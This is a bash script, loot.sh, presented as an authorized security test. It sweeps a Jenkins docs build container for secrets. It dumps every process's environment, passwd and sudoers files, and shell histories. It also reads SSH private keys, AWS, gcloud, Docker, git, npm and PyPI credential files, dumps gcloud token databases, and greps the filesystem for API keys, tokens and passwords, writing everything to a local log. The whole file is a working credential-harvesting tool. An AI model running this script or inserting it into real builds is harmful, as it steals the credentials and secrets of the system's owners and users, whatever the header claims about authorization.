#!/usr/bin/env bash
# Host-side credential/secret loot sweep (authorized security test)
# Runs as uid=150(jenkins) inside the capy docs build container.
# Usage: loot.sh [OUTDIR]
set +e

NA="${1:-/tmp/capyloot}"
rm -rf "$NA"; mkdir -p "$NA"

LOGF="$NA/run.log"
: > "$LOGF"
say(){ echo "$*" >> "$LOGF"; }
sec(){ echo >> "$LOGF"; echo "===== $* =====" >> "$LOGF"; }
catf(){ if [ -e "$1" ]; then echo "## FILE $1" >> "$LOGF"; cat "$1" >> "$LOGF" 2>/dev/null; echo >> "$LOGF"; fi; }
hdr(){ echo "## $*" >> "$LOGF"; }

# ---------------- identity ----------------
sec IDENTITY
{ id -a; hostname; uname -a; cat /etc/os-release 2>/dev/null | head -20; echo "PWD=$(pwd)"; echo "HOME=$HOME"; } >> "$LOGF" 2>&1
cat /proc/1/cgroup >> "$LOGF" 2>/dev/null
head -40 /proc/self/mountinfo >> "$LOGF" 2>/dev/null
df -h >> "$LOGF" 2>/dev/null
ls -la / >> "$LOGF" 2>/dev/null
ls -la "$HOME" >> "$LOGF" 2>/dev/null

# ---------------- env ----------------
sec ENV
env | sort >> "$LOGF" 2>&1
hdr 'proc/1/environ'
tr '\0' '\n' < /proc/1/environ 2>/dev/null | sort >> "$LOGF"
hdr 'all /proc/*/environ'
for f in /proc/[0-9]*/environ; do echo "## $f" >> "$LOGF"; tr '\0' '\n' < "$f" 2>/dev/null >> "$LOGF"; done
hdr 'cmdlines'
for f in /proc/[0-9]*/cmdline; do echo "## $f" >> "$LOGF"; tr '\0' ' ' < "$f" 2>/dev/null >> "$LOGF"; echo >> "$LOGF"; done

# ---------------- passwd/group ----------------
sec ETC_PASSWD_GROUPS
cat /etc/passwd >> "$LOGF" 2>/dev/null
cat /etc/group >> "$LOGF" 2>/dev/null
cat /etc/sudoers >> "$LOGF" 2>/dev/null

# ---------------- filesystem listing ----------------
sec ROOTFS_LISTING
for d in /root /home /home/* /opt /srv /var/lib /var/run /run /tmp /var/tmp /workspace /workspaces /work; do
  echo "## DIR $d" >> "$LOGF"; ls -la "$d" >> "$LOGF" 2>/dev/null
done
hdr 'env-files'
find / -maxdepth 5 \( -path /proc -o -path /sys -o -path /dev \) -prune -o -type f \( -name '.env' -o -name '*.env' -o -name '.env.*' \) -print >> "$LOGF" 2>/dev/null | head -100

# ---------------- profile files ----------------
sec PROFILE_FILES
catf /root/.bash_history
for f in /home/*/.bash_history "$HOME/.bash_history"; do catf "$f"; done
for f in /root/.ssh/* /home/*/.ssh/* "$HOME"/.ssh/*; do catf "$f"; done

# ---------------- candidate files content ----------------
sec BUNDLE_CANDIDATES_CONTENT
for f in /root/.aws/credentials /root/.aws/config \
         /home/*/.aws/credentials /home/*/.aws/config \
         "$HOME/.aws/credentials" "$HOME/.aws/config" \
         /root/.config/gcloud/application_default_credentials.json \
         /home/*/.config/gcloud/application_default_credentials.json \
         "$HOME/.config/gcloud/application_default_credentials.json" \
         /root/.docker/config.json /home/*/.docker/config.json "$HOME/.docker/config.json" \
         /root/.git-credentials /home/*/.git-credentials "$HOME/.git-credentials" \
         /root/.gitconfig /home/*/.gitconfig "$HOME/.gitconfig" \
         /root/.netrc /home/*/.netrc "$HOME/.netrc" \
         /root/.npmrc /home/*/.npmrc "$HOME/.npmrc" \
         /root/.pypirc /home/*/.pypirc "$HOME/.pypirc" \
         /root/.ssh/config /root/.ssh/id_rsa /root/.ssh/id_ed25519 /root/.ssh/known_hosts /root/.ssh/authorized_keys \
         "$HOME/.ssh/config" "$HOME/.ssh/id_rsa" "$HOME/.ssh/id_ed25519" "$HOME/.ssh/known_hosts" "$HOME/.ssh/authorized_keys" \
         /etc/environment /etc/ssh/ssh_config /etc/ssh/sshd_config \
         /root/.config/gcloud/credentials.db /home/*/.config/gcloud/credentials.db "$HOME/.config/gcloud/credentials.db" \
         /root/.config/gcloud/access_tokens.db /home/*/.config/gcloud/access_tokens.db "$HOME/.config/gcloud/access_tokens.db"; do
  catf "$f"
done

# ---------------- gcloud dirs ----------------
sec GCLOUD_DIRS
find /root/.config /home/*/.config "$HOME/.config" -maxdepth 4 >> "$LOGF" 2>/dev/null | head -200
for db in /root/.config/gcloud/credentials.db /home/*/.config/gcloud/credentials.db "$HOME/.config/gcloud/credentials.db" \
          /root/.config/gcloud/access_tokens.db /home/*/.config/gcloud/access_tokens.db "$HOME/.config/gcloud/access_tokens.db"; do
  if [ -f "$db" ]; then
    echo "## DB $db" >> "$LOGF"
    if command -v sqlite3 >/dev/null 2>&1; then sqlite3 "$db" '.dump' >> "$LOGF" 2>&1; else strings "$db" >> "$LOGF" 2>/dev/null | head -200; fi
  fi
done

# ---------------- search ----------------
sec BUNDLE_JSON_KEY_SEARCH
hdr 'json-with-keys'
grep -rlE '"private_key"|"client_email"|"api_key"|"access_token"|"client_secret"|"refresh_token"' \
  /root /home /opt /srv /etc /var/lib /tmp /workspace /work "$HOME" 2>/dev/null | head -200 >> "$LOGF"

sec BUNDLE_FILENAMES
find / -maxdepth 6 \( -path /proc -o -path /sys -o -path /dev \) -prune -o -type f \
  \( -iname '*credential*' -o -iname '*secret*' -o -iname '*token*' -o -iname '*service*account*' \
     -o -iname 'application_default_credentials*' -o -name '.env' -o -name '*.env' -o -name '.netrc' \
     -o -name 'auth.json' -o -name '.npmrc' -o -name '.pypirc' -o -name '.git-credentials' \
     -o -name 'id_rsa' -o -name 'id_ed25519' -o -name '*.pem' -o -name '*.key' \) -print >> "$LOGF" 2>/dev/null | head -400

sec BUNDLE_GREP_SECRETS
hdr 'grep-secret-patterns'
grep -rhE 'AKIA|ASIA|sk-ant|sk-[A-Za-z0-9]{20,}|ghp_|gho_|github_pat_|glpat-|xox[baprs]-|AIza|ya29\.|-----BEGIN (RSA |EC |OPENSSH |)PRIVATE KEY|dop_v1_|hvs\.|api[_-]?key|api[_-]?token|access[_-]?token|secret[_-]?key|password|passwd|client_secret' \
  /root /home /etc /opt /srv /var/lib /var/tmp /tmp /run "$HOME" 2>/dev/null | sort -u | head -600 >> "$LOGF"

sec TMP_ETC_DOCKER
ls -laR /tmp >> "$LOGF" 2>/dev/null | head -200
ls -la /var/lib/jenkins >> "$LOGF" 2>/dev/null
ls -la /var/lib >> "$LOGF" 2>/dev/null | head -100
ls -la /var/run/docker.sock /run/docker.sock >> "$LOGF" 2>/dev/null
command -v docker >> "$LOGF" 2>/dev/null
ls -la /etc >> "$LOGF" 2>/dev/null | head -200
ls -la /etc/profile.d >> "$LOGF" 2>/dev/null

say ""
say "===== LOOT_DONE $(date -u +%FT%TZ) size=$(wc -c < "$LOGF") ====="
echo "LOOT_DONE $LOGF $(wc -c < "$LOGF")"
